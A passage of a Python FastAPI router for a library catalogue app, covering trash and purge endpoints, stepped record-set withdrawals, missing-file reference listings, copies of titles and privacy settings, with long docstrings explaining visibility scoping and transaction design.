    The files are the part a soft delete leaves behind, and they are the
    standing cost of holding images on disk rather than in a row. **The shelf
    cover is not this function's**: it is named by the instance, and goes with
    the instance when the flush deletes its last item
    (`models._its_cover_goes_with_it`). Removing `<book id>.<ext>` here would
    delete the cover of whichever instance holds that number. `digital_loans.trash`
    deliberately removes nothing: a trashed book can be restored, and restoring
    one to a placeholder would be a delete that half happened.

    **The unlink waits for the commit, through `on_commit`.** This function
    used to do it itself, first thing, which made a file loss
    unrecoverable by any failure after it: the transaction rolls the DELETE
    back, so the member still has the book, and its `cover_url` now points at
    a file that no longer exists. Nothing logged it. Adding copies made that
    reachable through the ordinary scan flow, because one ISBN could be held by
    several trashed rows and freeing them could raise part way through. A
    `finally` would not have helped and neither would reordering: only a commit
    settles whether the row is gone, and flushing per book to get closer would
    put back the 3801 statements the "does not commit" note below exists to
    avoid.

    **Does not commit**, for that reason: emptying a trash of 500 books was
    3801 statements and 3.6 seconds of re-selecting.
    """
    # Read before the delete, which cascades the rows away. The cascade loads
    # this collection to delete it anyway, so naming the files costs nothing
    # the delete did not already spend.
    slots = [image.id for image in book.cover_images]
    # Before the delete, whose cascade would take the loans uncounted: the
    # monthly figures outlive the Book (`models.CirculationMonth`).
    lending.count_out(db, book)
    db.delete(book)
    # A partial rather than a lambda, so a failure's log line names the id.
    for image_id in slots:
        on_commit(db, partial(cover_store.remove_image_slot, image_id))


@router.get("/trash", response_model=Page[BookOut])
def list_trash(
    db: DbSession,
    current_user: CurrentUser,
    paging: Paging,
) -> Page[BookOut]:
    """What this member has deleted and could still put back.

    Declared before `/{book_id}`, like `/export`: FastAPI matches in
    declaration order, so the reverse would make this a request for the book
    with id "trash".

    Most recently deleted first. The trash is read to find something just lost,
    not to browse a history.
    """
    books, total = Shelf.trashed_by(db, current_user.id).page(
        paging.offset,
        paging.limit,
        Book.deleted_at.desc(),
        Book.id.desc(),
        load=Loading.SERIALISED,
    )
    return Page[BookOut](
        items=books_to_out(books, current_user, db),
        total=total,
        page=paging.page,
        page_size=paging.page_size,
    )


@router.get("/quotes", response_model=Page[QuoteWithBookOut])
def list_quotes(
    db: DbSession,
    current_user: CurrentUser,
    paging: Paging,
) -> Page[QuoteWithBookOut]:
    """Every passage the caller may see, from every book.

    Declared before `/{book_id}`, like `/trash` and `/export`: FastAPI matches
    in declaration order, so the reverse would make this a request for the book
    with id "quotes".

    **This is a book query wearing a different hat**, so both halves of it are
    rooted at the shelf and joined outward to `quotes`. Without that a quote
    from somebody else's private book would be listed here with its title and
    cover, which discloses the book, the passage and that the member owns it,
    in one 200. The count is scoped for the same reason: an unfiltered total
    announces how many are hidden.

    The count used to be spelled `count(Book.id)` rather than `count(Quote.id)`
    so that the AST guard could see it was a book query at all. That guard is
    gone and the spelling now carries no such weight, but it is left alone
    because the two are identical over an inner join on a primary key and
    changing it would be a diff with no reader.

    Newest first. A book's own quotes come back in reading order because a book
    has one; a list spanning the shelf does not, and the interesting end of it
    is the one somebody just added.

    Joined to the book rather than fetching one per row: a hundred quotes over
    ninety books is ninety extra statements, which is the N+1 `_books_to_out`
    exists to avoid.
    """
    # `count(Book.id)`, not `count(Quote.id)`. The two are identical here: an
    # inner join, and `Book.id` is a primary key that is never null. Both halves
    # below are rooted at the shelf, so nothing depends on which column is
    # counted.
    shelf = Shelf.seen_by(db, current_user.id)

    total = shelf.select(func.count(Book.id)).join(Quote, Quote.book_id == Book.id).scalar() or 0

    rows = (
        shelf.select(Quote, Book.title, Book.author, Book.cover_url)
        .join(Quote, Quote.book_id == Book.id)
        .options(joinedload(Quote.author))
        .order_by(Quote.created_at.desc(), Quote.id.desc())
        .offset(paging.offset)
        .limit(paging.limit)
        .all()
    )

    return Page[QuoteWithBookOut](
        items=[
            QuoteWithBookOut(
                **QuoteOut.model_validate(quote).model_dump(),
                book_title=title,
                book_author=author,
                book_cover_url=cover_url,
            )
            for quote, title, author, cover_url in rows
        ],
        total=total,
        page=paging.page,
        page_size=paging.page_size,
    )


@router.delete("/trash", response_model=PurgeResult)
def empty_trash(db: DbSession, current_user: CurrentUser) -> PurgeResult:
    """Delete for good every Book in the caller's trash that they may destroy:
    the ones they added, and for an admin also those nobody added.

    The rest of the listing is left where it is, not walked and not counted.
    There is no automatic expiry: this
    app has no scheduler, and a sweep at startup would delete on restart timing
    rather than on any schedule anybody chose.

    **Stepped as a set's purge is** (`_in_steps`): while `truncated`, call it
    again. A withdrawn vendor set puts up to 250,000 Books in an admin's trash,
    and purging them in one request outlasts any proxy (`_SLICE` says by how
    much). The trash page repeats the call, so one press still empties it.
    """
    mine = Shelf.trashed_by(db, current_user.id).where(_deliberately_purgeable_by(current_user))
    step = _in_steps(db, mine, _purging(db, current_user))
    return PurgeResult(purged=step.counted, truncated=step.truncated)


@router.delete("/import-batches/{batch_id}", response_model=BulkResult)
@refuses(404)
def trash_import_batch(
    batch_id: RowId,
    db: DbSession,
    current_user: Annotated[User, Depends(require_admin)],
) -> BulkResult:
    """Move every Book one CSV or MARC import added to the trash: the undo of an import.

    Admin only. The same reversible delete as `DELETE /{book_id}`, so each Book
    comes back by `POST /{book_id}/restore`. Only the Books the import created
    are its batch (`models.ImportBatch`): a Book it matched and filled gaps in
    was here before it and stays.

    `updated` counts the Books trashed and `unchanged` a copy that is out,
    which stays for `digital_loans.trash`'s reason. A Book of the batch already in the trash
    or purged is not counted, nor one another member has made private, which
    the admin's own shelf leaves out: `skipped` is always 0, since the batch
    names no ids the caller chose. Repeating the call trashes nothing more.
    """
    if db.get(ImportBatch, batch_id) is None:
        raise HTTPException(status_code=404, detail="No import batch has that id.")
    books = Shelf.seen_by(db, current_user.id).where(Book.import_batch_id == batch_id).all()
    hold_instances(db, book_ids=[book.id for book in books])
    stayed = len(digital_loans.trash(db, books))
    db.commit()
    return BulkResult(updated=len(books) - stayed, unchanged=stayed, skipped=0)


def _record_set_or_404(db: Session, record_set_id: int) -> None:
    if db.get(RecordSet, record_set_id) is None:
        raise HTTPException(status_code=404, detail="No record set has that id.")


#: How many Books one transaction of a set's withdraw, its purge or an empty trash writes.
#: **Never the whole set**: a withdraw hands a slice's ids to `hold_instances`,
#: `lending.unavailable_on` (twice) and `end_every` as one bound parameter each, and a set of
#: up to 250,000 Books (owner Q329) in one list is past pg8000's 65,535 parameters a
#: statement, a 500 that leaves the set unemptiable. A purge is stepped for its length,
#: 39 minutes for 33,000 Books in one request on a two core test node, past any proxy, with
#: its locks held throughout.
_SLICE: Final = 500


class _Stepped(NamedTuple):
    """What `_in_steps` did: the Books it met, what `act` counted of them, and whether the
    time budget cut it short with Books left."""

    met: int
    counted: int
    truncated: bool


def _in_steps(db: Session, shelf: Shelf, act: Callable[[list[Book]], int]) -> _Stepped:
    """Hand `shelf` to `act` a slice at a time in ascending id, committing each, until
    the shelf is walked or `record_sets.STEP_SECONDS` is spent (owner Q382: stepped as a
    load is, so no request outlasts a proxy and no write lock is held for the whole set).

    Each slice commits, so a step cut anywhere leaves every slice before it done and
    the rest untouched. The caller repeats the request to carry on, and each request
    starts again at the lowest id, so **`shelf` must hold only Books `act` takes off
    it**: a Book `act` leaves is walked again by every repeat, and enough of them
    below the rest stop each step before it reaches anything it can do. A slice reads one
    Book more than it acts on, so `truncated` is never true with nothing left.
    """
    until = deadline.in_(record_sets.STEP_SECONDS)
    met = counted = 0
    after = 0
    while True:
        read = shelf.where(Book.id > after).limited(_SLICE + 1, Book.id.asc())
        books = read[:_SLICE]
        if not books:
            return _Stepped(met, counted, truncated=False)
        after = books[-1].id
        counted += act(books)
        met += len(books)
        db.commit()
        if len(read) <= _SLICE:
            return _Stepped(met, counted, truncated=False)
        if deadline.left(until) <= 0:
            return _Stepped(met, counted, truncated=True)


def _purging(db: Session, user: User) -> Callable[[list[Book]], int]:
    """The act an empty trash and a set's purge hand `_in_steps`: purge each Book of a
    slice `_purgeable_by` gives `user` on purpose, and count them. Both hand it a shelf
    narrowed by `_deliberately_purgeable_by`, so it refuses none unless the two drift; a
    Book it refused would stay on the shelf for every repeat (`_in_steps`)."""

    def purge(books: list[Book]) -> int:
        purgeable = [book for book in books if _purgeable_by(book, user, deliberate=True)]
        for book in purgeable:
            _purge(book, db)
        return len(purgeable)

    return purge


@router.delete("/record-sets/{record_set_id}", response_model=RecordSetWithdrawStepOut)
@refuses(404)
def withdraw_record_set(
    record_set_id: RowId,
    db: DbSession,
    current_user: Annotated[User, Depends(require_admin)],
) -> RecordSetWithdrawStepOut:
    """Withdraw every Book of a vendor record set to the trash, as a load withdraws a record.

    Admin only. Each Book stays in the trash with its key, so the next load of the set
    restores the ones its file still names, and the set's purge deletes the rest for good.
    A Book a harvester could see leaves a deleted header, as any trashed Book does.

    **Stepped as a load is** (owner Q382): while `truncated`, call it again. Counted as
    `DELETE /import-batches/{id}` counts: `updated` the Books this step trashed,
    `unchanged` a copy that is out, `skipped` always 0. A repeat trashes nothing already
    trashed.
    """
    _record_set_or_404(db, record_set_id)

    def withdraw(books: list[Book]) -> int:
        hold_instances(db, book_ids=[book.id for book in books])
        return len(digital_loans.trash(db, books))

    of_the_set = Shelf.seen_by(db, current_user.id).where(Book.record_set_id == record_set_id)
    step = _in_steps(db, of_the_set, withdraw)
    return RecordSetWithdrawStepOut(
        updated=step.met - step.counted, unchanged=step.counted, skipped=0, truncated=step.truncated
    )


@router.delete("/record-sets/{record_set_id}/trash", response_model=PurgeResult)
@refuses(404)
def purge_withdrawn_of_record_set(
    record_set_id: RowId,
    db: DbSession,
    current_user: Annotated[User, Depends(require_admin)],
) -> PurgeResult:
    """Delete for good every withdrawn Book of a vendor record set (owner Q328).

    Admin only, and only the set's Books in the trash: a Book of it on the shelf, and every
    other Book in the trash, stays. A set Book has no adder, so `_purgeable_by` gives it to
    an admin's deliberate purge. A Book purged here is gone with its key, so a later load
    naming the record adds it as new. Its instance goes with it, since a set Book never
    shares one with the library's own copy (owner Q330).

    **Stepped as a load is** (owner Q382): while `truncated`, call it again. `purged`
    counts this step's.
    """
    _record_set_or_404(db, record_set_id)
    of_the_set = Shelf.trashed_by(db, current_user.id).where(
        Book.record_set_id == record_set_id, _deliberately_purgeable_by(current_user)
    )
    step = _in_steps(db, of_the_set, _purging(db, current_user))
    return PurgeResult(purged=step.counted, truncated=step.truncated)


# ── Files reported missing, across the shelf ──────────────────────────────────
#
# The one digital-reference route that is not per book. Its four siblings are
# in their own section far below, beside the writes they belong with; this one
# is **here**, on this side of the `/{book_id}` boundary, because FastAPI
# matches in declaration order and a two segment path is not what saves it: the
# day somebody declares `/{book_id}/missing` above, a request for this listing
# becomes a request for the book with id "digital-references". Declared with
# `/quotes`, `/trash` and `/export` for that reason.


@router.get("/digital-references/missing", response_model=Page[MissingDigitalReferenceOut])
def list_missing_digital_references(
    db: DbSession,
    current_user: CurrentUser,
    paging: Paging,
) -> Page[MissingDigitalReferenceOut]:
    """Every file the caller can see that a client looked for and did not find.

    The reader for `missing_since`. Without it the flag is answerable only one
    book at a time, so finding every flagged file is one request per book across
    the whole catalogue, and almost every book holds none.

    **Scoped by the Shelf and by nothing else, which is the table's own rule
    rather than a choice made here**: a reference is an ordinary field on a Book
    and carries no Member of its own, so its visibility is the Book's entirely.
    `models.DigitalReference` says that at the column, and it is why there is no
    `added_by_user_id` to scope by.

    **A narrower scope was written first and removed, and the reason is worth
    keeping.** The arm was `Book.added_by_user_id == current_user.id`, meant to
    give a member their own references and nobody else's. It cannot: any member
    who may read a Book may report a file on it, so the row's reporter is not
    the Book's adder and is recorded nowhere. That arm hid a member's own misses
    on Books somebody else added, which is the ordinary household case and the
    feature's main one, while still showing another member's paths on Books the
    caller added. A filter whose key is not the thing its reason names is not a
    narrowing, and "my own references" needs a reporter column on the table,
    which is a migration and not this route.

    **So say plainly what a row discloses**, since nothing here prevents it: a
    reference is `root_label` plus `relative_path`, an unverified path on
    somebody's machine, and the flag adds that a client could not reach it. This
    listing hands the caller every such row on the shelf they can see in one
    request, where reading them per book is one request each. It is the same
    disclosure at a different price, because a Book the caller cannot see is not
    on this shelf and its references are unreachable here as they are anywhere
    else.

    Rows are references, not books, and that is the decision this route makes
    rather than discovers. The flag is per location: a book at three paths with
    one gone is not a missing book, and a listing of books cannot say which of
    the three to go and look at. "Which of my books have gone missing" is read
    off the book column here; the reverse needs a request per book, which is the
    cost this route exists to remove.

    Newest miss first. A miss reported minutes ago is the one whose cause a
    member can still name (a drive unplugged, a folder moved this morning), and
    a client sweeping a directory posts its misses in one burst, so the burst
    arrives as a block rather than scattered down the tail. **Tied on the id**,
    because that burst shares one `CURRENT_TIMESTAMP` value: without the
    tiebreak two pages of one burst can repeat a row and drop another.

    Trashed books are absent, and that falls out of `Shelf.seen_by` rather than
    being a clause here.

    The total counts references, like the rows: a member with one book at three
    missing locations has three. It is scoped for the reason the quotes listing
    scopes its own, since an unscoped total announces how many rows are hidden.
    """
    shelf = Shelf.seen_by(db, current_user.id)
    flagged = DigitalReference.missing_since.isnot(None)

    total = (
        shelf.select(func.count(DigitalReference.id))
        .join(DigitalReference, DigitalReference.book_id == Book.id)
        .filter(flagged)
        .scalar()
        or 0
    )

    rows = (
        shelf.select(DigitalReference, Book.title, Book.author, Book.cover_url)
        .join(DigitalReference, DigitalReference.book_id == Book.id)
        .filter(flagged)
        .order_by(DigitalReference.missing_since.desc(), DigitalReference.id.desc())
        .offset(paging.offset)
        .limit(paging.limit)
        .all()
    )

    return Page[MissingDigitalReferenceOut](
        items=[
            MissingDigitalReferenceOut(
                **DigitalReferenceOut.model_validate(reference).model_dump(),
                book_title=title,
                book_author=author,
                book_cover_url=cover_url,
            )
            for reference, title, author, cover_url in rows
        ],
        total=total,
        page=paging.page,
        page_size=paging.page_size,
    )


# ── The references under one root, and a sweep of them ───────────────────────
#
# Declared on this side of `/{book_id}` for the reason the listing above is:
# `/digital-references` is one segment, so declared below it this would be a
# request for the book with id "digital-references".


@router.get("/digital-references", response_model=Page[DigitalReferenceOut])
@station_route
def list_digital_references_under_root(
    # No NUL, the body's rule (`schemas.digital._a_path_without_a_null`) for a
    # value that meets no model: a 422 rather than the 500 a NUL in a text
    # parameter is on PostgreSQL.
    root_label: Annotated[
        str,
        Query(min_length=1, max_length=DIGITAL_REFERENCE_PATH_MAX, pattern=r"^[^\x00]*$"),
    ],
    db: DbSession,
    current_user: CurrentUser,
    paging: Paging,
) -> Page[DigitalReferenceOut]:
    """Every reference the caller can see under one root, for a sweep of it.

    A re-picked folder knows which files it holds and nothing about which it
    used to: that is this listing. The client compares the two and answers
    through `POST /digital-references/sweep`.

    **Scoped by the Shelf, as the missing listing is and for its reason**: a
    reference carries no Member of its own. Paginated, oldest first, so a
    client walking the pages meets each row once.
    """
    shelf = Shelf.seen_by(db, current_user.id)
    under = DigitalReference.root_label == root_label

    total = (
        shelf.select(func.count(DigitalReference.id))
        .join(DigitalReference, DigitalReference.book_id == Book.id)
        .filter(under)
        .scalar()
        or 0
    )
    rows = (
        shelf.select(DigitalReference)
        .join(DigitalReference, DigitalReference.book_id == Book.id)
        .filter(under)
        .order_by(DigitalReference.id)
        .offset(paging.offset)
        .limit(paging.limit)
        .all()
    )
    return Page[DigitalReferenceOut](
        items=[DigitalReferenceOut.model_validate(row) for row in rows],
        total=total,
        page=paging.page,
        page_size=paging.page_size,
    )


@router.post("/digital-references/sweep", response_model=SweepOut)
@station_route
def sweep_digital_references(
    payload: SweepIn,
    db: DbSession,
    current_user: CurrentUser,
) -> SweepOut:
    """Record what a re-picked folder found: each sighting, and each miss.

    The two per reference routes in one request. A miss is the per reference
    flag's rule unchanged: `missing_since` set once, the row never deleted. A
    sighting is the per reference report's rule: it clears `missing_since`,
    confirms the row, and fills in a fingerprint the row is missing without
    ever replacing a different one. A sweep of a few hundred files is then a
    request or two rather than a request a file.

    **The client sends sightings at the pick and misses only on a press**,
    because a root is only a folder name: one member's pick of their own
    "Calibre Library" would otherwise flag every file another member saved
    from theirs.

    **Who may flag a reference is who may write its Book**, the rule
    `dependencies.book_for_write` states for the per reference routes. That
    rule is every Book on the caller's shelf, so the rows are resolved through
    `Shelf.seen_by`: a reference on another member's private Book is not
    reached, and answers exactly as an id that does not exist.

    **Only references under `root_label` are written.** A sweep is one
    folder's account of itself, and a file under another root is not one it
    looked for.
    """
    swept = file_references.sweep(db, current_user.id, payload)
    db.commit()
    return swept


# ── Which Books already hold these files ──────────────────────────────────────
#
# Declared on this side of `/{book_id}` for the reason the listing above is.


@router.post("/file-holders", response_model=list[HoldersOut])
@station_route
def find_file_holders(
    payload: HoldersIn,
    db: DbSession,
    current_user: CurrentUser,
) -> list[HoldersOut]:
    """Which Books the caller can see already hold each of these files.

    One answer per file, in the order asked. A file is named by its location,
    by KOReader's partial MD5, or both, and a reference matching **either** is a
    holder: a location is what a folder pick knows for certain, and a digest is
    what survives the file being moved and is all a KOReader device sends.

    **Scoped by the Shelf, so a Book the caller cannot see answers exactly as no
    Book does**: an empty list, never a refusal that would confirm it exists.
    Trashed Books are absent for the same reason.

    **A read, sent as a POST** because the question is a list of up to
    `MAX_FILES_PER_LOOKUP` paths, each up to a path's length, which no query
    string carries.

    One statement for the whole list, and the location is matched in Python on
    the rows it returns. The statement narrows on the path alone, because a
    path and a root can only be paired in SQL by row value comparisons whose
    spelling differs between the two engines; the root is then compared here.
    """
    return file_references.holders(db, current_user.id, payload.files)


@router.post("/{book_id}/relink", response_model=BookOut)
@refuses(404)
def relink_copy(
    payload: RelinkRequest,
    copy: BookForOwner,
    db: DbSession,
    current_user: CurrentUser,
) -> BookOut:
    """Move one copy onto another title, offered beside merge (owner, Q232).

    The title is the one `target_id` is a copy of. **Only the copy moves**
    (owner, Q233): it keeps its loans, pickups, notes and every other row of
    its own, and the target keeps its own description. Nothing is deleted but
    a source title the move leaves with no copy, since a title never stands
    empty (`docs/data-model.md`); whoever waited for it or listed it then
    waits for the target (`folding.relink`). A copy out on loan or put aside
    may move, unlike a merge's loser, since nothing about it is deleted.

    Who may: the member who added the copy, or an admin, as a merge's loser
    (403). The target need only be visible (404 otherwise, never 403). Refused
    with 400 where the copy is already of that title, and with 409 where
    either Book is a vendor's licensed ebook (`code: record_set_book`), where
    the move would show a private title's description to somebody it is
    hidden from now (`code: private_title`), and where another change met it.
    """
    target = Shelf.seen_by(db, current_user.id).where(Book.id == payload.target_id).first()
    if target is None:
        raise HTTPException(status_code=status.HTTP_404_NOT_FOUND, detail="Book not found")
    if target.instance_id == copy.instance_id:
        raise HTTPException(status_code=400, detail="That copy is already a copy of that title")
    with (
        _a_set_book_answers_409("A vendor's licensed ebook never shares a title with another copy."),
        _a_private_title_answers_409(),
        a_lost_race_answers_409(db, _MET_ANOTHER_RELINK),
    ):
        folding.relink(db, copy, target)
        db.commit()
    db.refresh(copy)
    return book_to_out(copy, current_user, db)


# ── Single book ───────────────────────────────────────────────────────────────


@router.get("/{book_id}", response_model=BookOut)
def get_book(book: BookForRead, db: DbSession, current_user: CurrentUser) -> BookOut:
    return book_to_out(book, current_user, db)


# ── Copies ────────────────────────────────────────────────────────────────────
#
# A library that holds two paperbacks of one title owns two objects, and every
# per-object fact in `books` (location, condition, what was paid, who has it)
# is already written per row. So a copy is a second item of the first one's
# instance.
#
# The instance is the whole distinction between a copy and a duplicate. Two
# instances that name the same book are an accident, refused by the add door
# (`_free_the_isbn`) and offered to `/duplicates` to merge. Two items of one
# instance are a deliberate statement by somebody who pressed a button that
# said "add another copy", and neither the door nor the duplicate finder
# touches them.

#: The facts about the **work** a copy's item holds itself, beside the instance
#: it shares with the book it copies, which carries the rest of the description
#: and where the record came from. Taken from the book being copied rather
#: than accepted from the caller: a payload that can restate
#: them is a payload that can disagree with them, and two rows claiming to be
#: copies of each other while naming different books is a state nothing else in
#: this app knows how to render.
#:
#: Which columns those are is `book_columns`', not this route's: a tuple written
#: out here would relate to `Book` through nothing, and that module refuses to
#: import when a column of `books` is classified nowhere. `cover_url` arrives
#: with the instance, as the rest of the description does.
#:
#: **A local name rather than the import at the call site**, because
#: `enums.BookIdentifierScheme.GOOGLE_BOOKS` names this one in prose and that
#: docstring is the column's description in `openapi.json`. Spelling it away is
#: a client regeneration.
_WORK_FIELDS: Final = book_columns.COPIED_FROM_THE_BOOK

#: The most copies one press of "add another copy" makes. A class set or a
#: delivery of one title is tens; a hundred bounds the rows, accession numbers
#: and tally entries one request writes, and a typed extra zero is refused
#: rather than filed as a thousand books.
COPIES_AT_ONCE_MAX: Final = 100

#: How many copies to add, a query parameter rather than a field of
#: `CopyCreate`: that body is what each copy *is* (`book_columns.COPY_DETAIL`
#: is exactly its fields), and how many there are is a fact about the press.
_HowMany = Annotated[
    int,
    Query(
        ge=1,
        le=COPIES_AT_ONCE_MAX,
        description="How many copies to add, each with the same details. One when absent.",
    ),
]


@router.get("/{book_id}/copies", response_model=list[BookOut])
@station_route
def list_copies(book: BookForRead, db: DbSession, current_user: CurrentUser) -> list[BookOut]:
    """Every copy of this title the caller may see, this one included.

    A one-element list for almost every book in the catalogue, and that is the
    honest answer rather than an empty one: the book in hand is a copy, it is
    just the only one.

    Ordered by id, which is the order they were added. There is no first copy
    in the data model and this does not invent one; it is the order that stays
    the same between two reads.
    """
    copies = (
        Shelf.seen_by(db, current_user.id)
        .where(Book.instance_id == book.instance_id)
        .all(Book.id.asc(), load=Loading.SERIALISED)
    )
    return books_to_out(copies, current_user, db)


@router.post("/{book_id}/copies", response_model=BookOut, status_code=status.HTTP_201_CREATED)
@refuses(403)
@station_route
def add_copy(
    payload: CopyCreate,
    book: BookForWrite,
    db: DbSession,
    current_user: CurrentUser,
    count: _HowMany = 1,
) -> BookOut:
    """Record that the library holds another copy of this book, or `count` of them.

    **Several at once is a delivery**: every copy gets the same details from
    the body, and each is its own row with its own accession number, as `count`
    presses would make. The answer is the first of them, the lowest id, which
    is where `GET /{id}/copies` starts them, and that route lists them all.
    All or none: they are written in one transaction.

    The deliberate half of the ISBN collision. Scanning a book already on the
    shelf answers 409 exactly as it always has, because the overwhelmingly
    common reason for it is a second pass through the same bookcase; this
    endpoint is the other reason, and it is reached by pressing something that
    says so rather than by the app guessing.

    **`is_private` is inherited, never chosen here.** A copy of a private book
    that came back public would disclose the book. The caller added the copy,
    so they are its owner and `PATCH /{id}/privacy` can change it afterwards.

    **Reading state is not copied.** Status, rating, progress, notes, quotes
    and loans all belong to a person and an object, and the new object is one
    nobody has read yet. Tags are copied: they describe the work, and
    re-picking six of them for a second paperback is exactly the friction this
    feature exists to remove.

    **A vendor's licensed ebook, a record set's Book, takes no copy**: 409
    carrying `code: record_set_book`. The vendor's update rewrites its
    description, so the library's own copy is a book of its own.
    """
    _refuse_a_copy_of_a_set_book(book)
    # A station never reaches a private Book here: its Shelf leaves one out
    # (`shelf.join_station`), so `book_for_write` answers 404. The copy would
    # inherit the privacy, a station may not create a private Book
    # (`scan_add`), and making it public would disclose this one.
    _checked_collection(db, payload.collection_id, current_user.id)
    _refuse_marked_filing(db, payload.collection_id, [], current_user)

    at = datetime.now(UTC).replace(tzinfo=None)
    copies = [
        Book(
            # The same instance, never a copy of its description: an edit of
            # the title from either item is then an edit of both.
            instance=book.instance,
            **{field: getattr(book, field) for field in _WORK_FIELDS},
            **payload.model_dump(),
            is_private=book.is_private,
            added_by_user_id=current_user.id,
            # Somebody adding a copy is holding it, which is the same reason
            # `ownership` defaults to OWNED on a scan.
            ownership=OwnershipStatus.OWNED,
            tags=list(book.tags),
        )
        for _ in range(count)
    ]
    db.add_all(copies)
    # For `_create_book`'s reason: numbered in the transaction that adds it.
    # One flush, so the ids and the accession numbers follow the order added.
    db.flush()
    # One queue for the delivery, so its labels print on one sheet
    # (`printing.queue_labels`).
    printing.queue_labels(db, [each.id for each in copies if each.take_accession()], at)
    for each in copies:
        tallies.count_holding(db, each, None, at)
    db.commit()
    copy = copies[0]
    db.refresh(copy)

    # The copy shares its instance's cover, a held file included, so nothing
    # is copied. A remote URL or none is resolved and held here as every
    # other add path does, under the instance's name, for both items at once.
    if _store_cover(copy):
        db.commit()
        db.refresh(copy)
    return book_to_out(copy, current_user, db)


@router.patch("/{book_id}/collection", response_model=BookOut)
@refuses(403)
def set_collection(
    payload: CollectionAssign,
    book: BookForWrite,
    db: DbSession,
    current_user: CurrentUser,
) -> BookOut:
    """File this book into a collection, or take it out of one.

    `BookForWrite`, not `BookForOwner`. A collection is shelving, and a public
    book is a shared shelf that any member may curate, exactly like its tags
    and its location. Privacy is the one thing reserved to the owner, and this
    is deliberately not that: filing a book into an open collection changes
    nothing about who can see it. Filing into a restricted one does, and only
    an admin is told such a collection exists (`_checked_collection`), so only
    an admin files there. Filing into any other marked one, or out of an
    approval one, is an admin's too (`_refuse_marked_filing`), since the mark
    decides how the library lends the copy.

    **Per book row, so per copy.** Filing one paperback does not file the
    other, which is the point of two rows: see `models.Book.collection_id`.
    """
    collection_id = _checked_collection(db, payload.collection_id, current_user.id)
    _refuse_filing_a_loan_restricted(db, collection_id, [book])
    _refuse_marked_filing(db, collection_id, [book], current_user)
    book.collection_id = collection_id
    db.commit()
    db.refresh(book)
    return book_to_out(book, current_user, db)


#: Why a harvested Book stays public: the 409 `set_privacy` answers.
_HARVESTED_STAYS_PUBLIC: Final = (
    "A harvested book belongs to nobody, so it cannot be made private: nobody could see it. "
    "Move it to the trash instead if it should not be shown."
)

#: The `detail.code` on the 409 a member meets making private a copy on an
#: approval shelf, which `set_privacy` says why it refuses.
APPROVAL_COPY_STAYS_PUBLIC: Final = "approval_copy_stays_public"


@router.patch("/{book_id}/privacy", response_model=BookOut)
def set_privacy(
    payload: PrivacyUpdate,
    book: BookForOwner,
    db: DbSession,
    current_user: CurrentUser,
) -> BookOut:
    """Make a Book private or public.

    **A harvested Book cannot be made private, and the refusal is a 409 here
    rather than the database's.** It has no adder, so private it would be seen
    by nobody, the admin who pressed the switch included, and
    `ck_books_harvested_is_nobodys_and_public` refuses the row: without this
    check that refusal surfaces as a 500. Only an admin reaches a harvested Book
    through `BookForOwner`, so the refusal says what to do instead.

    **A member may not make private a copy on an approval shelf** (owner, Q163
    of ticket 824), a 409 with `APPROVAL_COPY_STAYS_PUBLIC`: no admin sees a
    private copy, so `lending.needs_approval` exempts one, and the approval
    would otherwise be one toggle away for its adder. Making one public again
    is never refused.
    """
    if not harvested_is_nobodys_and_public(book.harvest_id, book.added_by_user_id, payload.is_private):
        raise HTTPException(status_code=status.HTTP_409_CONFLICT, detail=_HARVESTED_STAYS_PUBLIC)
    if payload.is_private and not current_user.is_admin and lending.needs_approval(book):
        raise HTTPException(
            status_code=status.HTTP_409_CONFLICT,
            detail={
                "message": "A copy on an approval shelf stays public: ask an admin to refile it first.",
                "code": APPROVAL_COPY_STAYS_PUBLIC,
            },
        )
    book.is_private = payload.is_private
    db.commit()
    db.refresh(book)
    return book_to_out(book, current_user, db)


@router.delete("/{book_id}", status_code=status.HTTP_204_NO_CONTENT)
def delete_book(book: BookForWrite, db: DbSession) -> None:
    """Move a book to the trash. Reversible with `POST /{id}/restore`.

    The row stays and `deleted_at` is stamped. A delete is one tap away from
    every book, it is the only action here that repeating does not undo, and a
    catalogue is somebody's hours of typing. Reviews of the competition make
    the same complaint about all of them: the app does not say what was
    deleted and offers no way to put it back.

    The status code is unchanged at 204, so nothing calling this has to know.

    **Trashing a copy that is out is a 409** carrying `code: copy_on_loan`
    (owner, Q229), as withdrawing one is: the patron still has it, or it is
    put aside for one, and a trashed Book's loan can be neither returned nor
    charged. Return it, or close its pickup, first.
    """
    if digital_loans.trash(db, [book]):
        raise _a_copy_on_loan(
            "A copy on loan or put aside for a reader stays out of the trash till it is back."
        )
    db.commit()


@router.post("/{book_id}/restore", response_model=BookOut)
def restore_book(book: BookInTrash, db: DbSession, current_user: CurrentUser) -> BookOut:
    """Put a trashed book back on the shelf.

    Everything comes back with it: tags, notes, quotes, its loan history and
    every member's reading status, because none of it ever left. That is the
    difference between this and re-adding the book by hand, and it is the whole
    point. No loan of the copy was open, since a copy that is out is refused
    the trash; a loan of its file ended at the trash and stays ended.
    """
    digital_loans.restore(db, book)
    db.commit()
    db.refresh(book)
    return book_to_out(book, current_user, db)


@router.delete("/{book_id}/permanent", status_code=status.HTTP_204_NO_CONTENT)
def purge_book(book: BookInTrash, db: DbSession, current_user: CurrentUser) -> None:
    """Delete one trashed book for good, if `_purgeable_by` lets the caller.

    A Book it refuses is in the caller's trash view, so it answers 409 rather
    than 404, as the add door answers the same Book, and stays in the trash,
    where it can still be put back. Not `book_for_owner`'s 403, whose admin
    exception this rule does not have.
    """
    if not _purgeable_by(book, current_user, deliberate=True):
        raise HTTPException(
            status_code=status.HTTP_409_CONFLICT,
            detail="Only the member who added this book, or an admin if nobody did, may delete it for good.",
        )
    _purge(book, db)
    db.commit()


@router.put("/{book_id}/status", response_model=BookOut)
def update_status(
    payload: BookStatusUpdate,
    book: BookForRead,
    db: DbSession,
    current_user: CurrentUser,
) -> BookOut:
    """Set the caller's own reading status. Read access is enough: a status is
    personal to the member setting it and changes nothing for anyone else."""
    Reading.by(db, current_user.id).mark(book.id, payload.status)
    db.commit()
    return book_to_out(book, current_user, db)


# ── Reading progress ──────────────────────────────────────────────────────────
#
# Declared here, beside the status endpoint they cooperate with, rather than up
# with `/export` and `/search`. The route-order gotcha does not reach these:
# it is about a **literal** first segment losing to `/{book_id}`, and
# `/{book_id}/progress` shares no shape with `/{book_id}` to lose to. See
# `docs/decisions.md`.
#
# All three take `BookForRead`. Progress is personal and changes nothing for
# anybody else, exactly like status and rating, so read access is the right
# gate. Every query filters on `user_id` **as well**: the book being visible
# says nothing about whose reading of it the caller may see.


@router.get("/{book_id}/progress", response_model=list[ProgressOut])
def list_progress(
    book: BookForRead,
    db: DbSession,
    current_user: CurrentUser,
) -> list[ReadingProgress]:
